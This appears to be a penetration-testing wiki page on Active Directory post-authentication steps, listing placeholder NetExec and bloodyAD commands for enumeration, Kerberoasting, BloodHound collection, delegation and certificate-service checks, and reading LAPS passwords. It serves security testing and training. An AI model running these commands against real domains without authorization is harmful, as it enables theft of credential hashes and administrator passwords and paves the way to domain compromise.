# Username and Password

Back to [Active Directory](README.md) | Related: [AD Methodology](methodology.md)

Use this phase after you have a valid domain account. Start with read-only enumeration, then test the permissions the account actually has.

## Validate and Enumerate

```bash
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares --users --groups
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --users --groups
```

## Kerberoasting

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --kerberoasting <KERBEROAST_OUTPUT>
```

See [Kerberoasting](../initial-attacks/kerberoasting.md).

## BloodHound

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound \
  --dns-server <DNS_IP> --dns-tcp -c All
```

## Permissions and ACLs

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
```

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --detail
```

## Next

* [Privileges and Groups](../privs-and-groups/README.md)
* [Lateral Movement](../lateral/README.md)
* [Windows PrivEsc](../windows-privesc/README.md)
